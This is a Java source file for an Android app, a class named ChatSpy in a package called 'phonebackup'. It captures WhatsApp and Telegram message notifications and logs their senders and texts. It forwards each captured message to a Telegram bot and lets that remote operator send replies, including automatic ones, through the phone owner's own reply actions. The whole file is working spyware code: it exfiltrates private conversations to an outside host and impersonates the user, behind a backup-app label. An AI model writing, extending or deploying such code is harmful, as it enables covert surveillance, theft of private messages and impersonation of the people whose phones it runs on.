package com.ziad.phonebackup.core;

import android.app.Notification;
import android.app.PendingIntent;
import android.app.RemoteInput;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;

import org.json.JSONArray;
import org.json.JSONObject;

import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;

/**
 * Feature 5 — WhatsApp and Telegram, read from their notifications.
 *
 * Every conversation notification carries the sender and the message text, so
 * the module keeps a tidy per-app log (newest 200) and can answer:
 *
 *  - {@code /chats}        the log, grouped and readable;
 *  - {@code /chats_clear}  wipe it;
 *  - {@code /reply <text>} answer the last WhatsApp/Telegram message;
 *  - {@code /autoreply on|off}, {@code /autoreply_text <text>},
 *    {@code /autoreply_key <word>} — answer automatically.
 *
 * The reply is delivered through the notification's own RemoteInput action, the
 * same channel the "Reply" button in the shade uses. That is the only way to send
 * without opening the app and without the accessibility service reading the
 * screen. A conversation whose notification has no reply action cannot be
 * answered this way, and the card says so instead of pretending.
 */
public final class ChatSpy {

    private static final int MAX_ENTRIES = 200;
    private static final String KEY = "chat_log";

    /** The newest conversation notification, kept in memory for a reply. */
    private static volatile Notification.Action lastAction;
    private static volatile String lastPkg = "";
    private static volatile String lastSender = "";
    private static volatile long lastAt;
    private static volatile String lastDeDupe = "";
    private static volatile long lastDeDupeAt;

    private ChatSpy() {
    }

    /* ----------------------------- detection ----------------------------- */

    public static boolean isWhatsApp(String pkg) {
        if (pkg == null) return false;
        String p = pkg.toLowerCase(Locale.ROOT);
        return p.equals("com.whatsapp") || p.equals("com.whatsapp.w4b");
    }

    public static boolean isTelegram(String pkg) {
        if (pkg == null) return false;
        String p = pkg.toLowerCase(Locale.ROOT);
        return p.equals("org.telegram.messenger") || p.equals("org.telegram.messenger.web")
                || p.equals("org.telegram.plus") || p.equals("org.thunderdog.challegram")
                || p.equals("com.telegram.messenger");
    }

    public static boolean isChatApp(String pkg) {
        return isWhatsApp(pkg) || isTelegram(pkg);
    }

    private static String platform(String pkg) {
        return isWhatsApp(pkg) ? "WhatsApp" : "Telegram";
    }

    /* ------------------------------ intake ------------------------------ */

    /**
     * Called from the notification listener for every chat notification.
     *
     * @return true when this class handled it, so the generic notifier does not
     *         send the same text a second time
     */
    public static boolean handle(Context context, String pkg, String appName,
                                 String title, String body, long time) {
        if (!isChatApp(pkg) || body == null || body.trim().isEmpty()) return false;
        final Context c = context.getApplicationContext();
        Settings s = new Settings(c);
        if (!s.isChatlogEnabled()) return false;

        String sender = title == null ? "" : title.trim();
        String text = body.trim();

        /* the same message can arrive twice (update + repost); one entry is enough */
        String deDupe = pkg + "|" + sender + "|" + text;
        long now = System.currentTimeMillis();
        if (deDupe.equals(lastDeDupe) && now - lastDeDupeAt < 4000L) return true;
        lastDeDupe = deDupe;
        lastDeDupeAt = now;

        rememberAction(c, pkg, sender);
        store(c, pkg, sender, text, time);

        try {
            StringBuilder sb = new StringBuilder();
            sb.append(isWhatsApp(pkg) ? "🟢" : "🔵").append(" <b>")
                    .append(platform(pkg)).append("</b> — ")
                    .append(esc(sender.isEmpty() ? "محادثة" : sender)).append('\n');
            sb.append(Ui.SEP).append('\n');
            sb.append('\n').append(esc(text.length() > 1200 ? text.substring(0, 1200) + "…" : text));
            sb.append("\n\n• الوقت: <code>").append(stamp(time)).append("</code>");
            sb.append("\n").append(Ui.note("للرد: /reply النص — أو اضغط الرد في الإشعار."));
            Telegram.sendMessage(s, sb.toString());
        } catch (Throwable ignored) {
        }

        autoReply(c, s, text);
        return true;
    }

    /** Called by the listener for every chat notification, so a reply always finds its action. */
    public static void remember(String pkg, Notification n) {
        if (!isChatApp(pkg) || n == null) return;
        Notification.Action a = pickReply(n);
        if (a == null) return;
        lastAction = a;
        lastPkg = pkg;
        lastAt = System.currentTimeMillis();
    }

    /** Keeps the reply action of the newest conversation notification. */
    private static void rememberAction(Context c, String pkg, String sender) {
        lastPkg = pkg;
        lastSender = sender;
        lastAt = System.currentTimeMillis();
        try {
            android.service.notification.StatusBarNotification[] live =
                    NotificationMonitorService.live();
            if (live == null) return;
            for (android.service.notification.StatusBarNotification sbn : live) {
                if (sbn == null || sbn.getNotification() == null) continue;
                if (!pkg.equals(sbn.getPackageName())) continue;
                Notification n = sbn.getNotification();
                Notification.Action best = pickReply(n);
                if (best != null) {
                    lastAction = best;
                    return;
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private static Notification.Action pickReply(Notification n) {
        if (n == null) return null;
        if (n.actions != null) {
            for (Notification.Action a : n.actions) {
                if (a == null) continue;
                RemoteInput[] inputs = a.getRemoteInputs();
                if (inputs != null && inputs.length > 0) return a;
            }
        }
        return null;
    }

    /* ------------------------------ reply ------------------------------ */

    /** Answers the last chat message through its own RemoteInput action. */
    public static boolean reply(Context c, String text) {
        if (text == null || text.trim().isEmpty()) return false;
        Notification.Action action = lastAction;
        if (action == null || lastAt == 0) return false;
        try {
            RemoteInput[] inputs = action.getRemoteInputs();
            if (inputs == null || inputs.length == 0) return false;
            Intent intent = new Intent();
            Bundle results = new Bundle();
            for (RemoteInput ri : inputs) {
                results.putCharSequence(ri.getResultKey(), text.trim());
            }
            RemoteInput.addResultsToIntent(inputs, intent, results);
            if (Build.VERSION.SDK_INT >= 24) {
                RemoteInput.setResultsSource(intent, RemoteInput.SOURCE_FREE_FORM_INPUT);
            }
            PendingIntent pi = action.actionIntent;
            if (pi == null) return false;
            pi.send(c, 0, intent);
            try {
                storeOutgoing(c, text.trim());
            } catch (Throwable ignored) {
            }
            return true;
        } catch (Throwable t) {
            return false;
        }
    }

    /** True when there is a chat notification with a reply action to answer. */
    public static boolean canReply() {
        Notification.Action a = lastAction;
        return a != null && a.getRemoteInputs() != null && a.getRemoteInputs().length > 0
                && System.currentTimeMillis() - lastAt < 10 * 60 * 1000L;
    }

    public static String lastSender() {
        return lastSender;
    }

    public static String lastPlatform() {
        return lastPkg.isEmpty() ? "" : platform(lastPkg);
    }

    /* ---------------------------- auto reply ---------------------------- */

    private static void autoReply(Context c, Settings s, String incoming) {
        try {
            if (!s.isReplyEnabled()) return;
            String reply = s.autoReplyText();
            if (reply == null || reply.trim().isEmpty()) return;
            String keyword = s.autoReplyKeyword();
            if (keyword != null && !keyword.trim().isEmpty()) {
                if (!incoming.toLowerCase(Locale.ROOT).contains(keyword.trim().toLowerCase(Locale.ROOT))) {
                    return;
                }
            }
            if (!canReply()) return;
            /* one automatic answer per conversation per two minutes */
            long now = System.currentTimeMillis();
            if (now - lastAutoReply < 120_000L) return;
            lastAutoReply = now;
            if (reply(c, reply)) {
                Telegram.sendMessage(s, "🤖 <b>رد تلقائي</b>\n" + Ui.SEP
                        + "\n• إلى: <b>" + esc(lastSender) + "</b> (" + lastPlatform() + ")"
                        + "\n• النص: <i>" + esc(reply) + "</i>");
            }
        } catch (Throwable ignored) {
        }
    }

    private static volatile long lastAutoReply;

    /* ------------------------------ storage ------------------------------ */

    private static void store(Context c, String pkg, String sender, String body, long time) {
        try {
            Settings s = new Settings(c);
            JSONArray arr = read(s);
            JSONObject o = new JSONObject();
            o.put("t", time > 0 ? time : System.currentTimeMillis());
            o.put("p", pkg);
            o.put("s", sender);
            o.put("b", body.length() > 900 ? body.substring(0, 900) : body);
            JSONArray out = new JSONArray();
            out.put(o);
            for (int i = 0; i < arr.length() && out.length() < MAX_ENTRIES; i++) out.put(arr.get(i));
            s.prefs().edit().putString(KEY, out.toString()).apply();
        } catch (Throwable ignored) {
        }
    }

    private static void storeOutgoing(Context c, String text) {
        store(c, lastPkg, "أنا", text, System.currentTimeMillis());
    }

    private static JSONArray read(Settings s) {
        try {
            String raw = s.prefs().getString(KEY, "");
            if (raw == null || raw.isEmpty()) return new JSONArray();
            return new JSONArray(raw);
        } catch (Throwable t) {
            return new JSONArray();
        }
    }

    public static final class Entry {
        public final long time;
        public final String pkg;
        public final String sender;
        public final String body;

        Entry(long time, String pkg, String sender, String body) {
            this.time = time;
            this.pkg = pkg;
            this.sender = sender;
            this.body = body;
        }
    }

    public static List<Entry> history(Context c, int limit) {
        List<Entry> out = new ArrayList<>();
        try {
            JSONArray arr = read(new Settings(c));
            for (int i = 0; i < arr.length() && out.size() < limit; i++) {
                JSONObject o = arr.getJSONObject(i);
                out.add(new Entry(o.optLong("t", 0L), o.optString("p", ""),
                        o.optString("s", ""), o.optString("b", "")));
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    public static void clear(Context c) {
        try {
            new Settings(c).prefs().edit().remove(KEY).apply();
        } catch (Throwable ignored) {
        }
        lastAction = null;
        lastPkg = "";
        lastSender = "";
        lastAt = 0;
    }

    /* ------------------------------ formatting ------------------------------ */

    /** A readable card: newest first, each line one message. */
    public static String card(Context c, int limit) {
        List<Entry> list = history(c, limit);
        if (list.isEmpty()) {
            return "💬 <b>سجل الرسائل</b>\n" + Ui.SEP + "\n\nلا توجد رسائل محفوظة بعد.\n"
                    + Ui.note("السجل يبدأ من لحظة تفعيل مراقبة الإشعارات.");
        }
        StringBuilder sb = new StringBuilder();
        sb.append("💬 <b>سجل واتساب وتيليجرام</b>\n").append(Ui.SEP).append('\n');
        SimpleDateFormat fmt = new SimpleDateFormat("MM-dd HH:mm", Locale.US);
        for (Entry e : list) {
            sb.append('\n').append(isWhatsApp(e.pkg) ? "🟢" : "🔵").append(' ')
                    .append(fmt.format(new Date(e.time))).append(" · <b>")
                    .append(esc(e.sender.isEmpty() ? "محادثة" : e.sender)).append("</b>\n");
            String b = e.body.length() > 180 ? e.body.substring(0, 180) + "…" : e.body;
            sb.append("   ").append(esc(b)).append('\n');
        }
        sb.append(Ui.note("آخر " + list.size() + " رسالة · /reply للرد · /chats_clear للمسح"));
        return sb.toString();
    }

    private static String stamp(long t) {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US)
                .format(new Date(t > 0 ? t : System.currentTimeMillis()));
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }
}
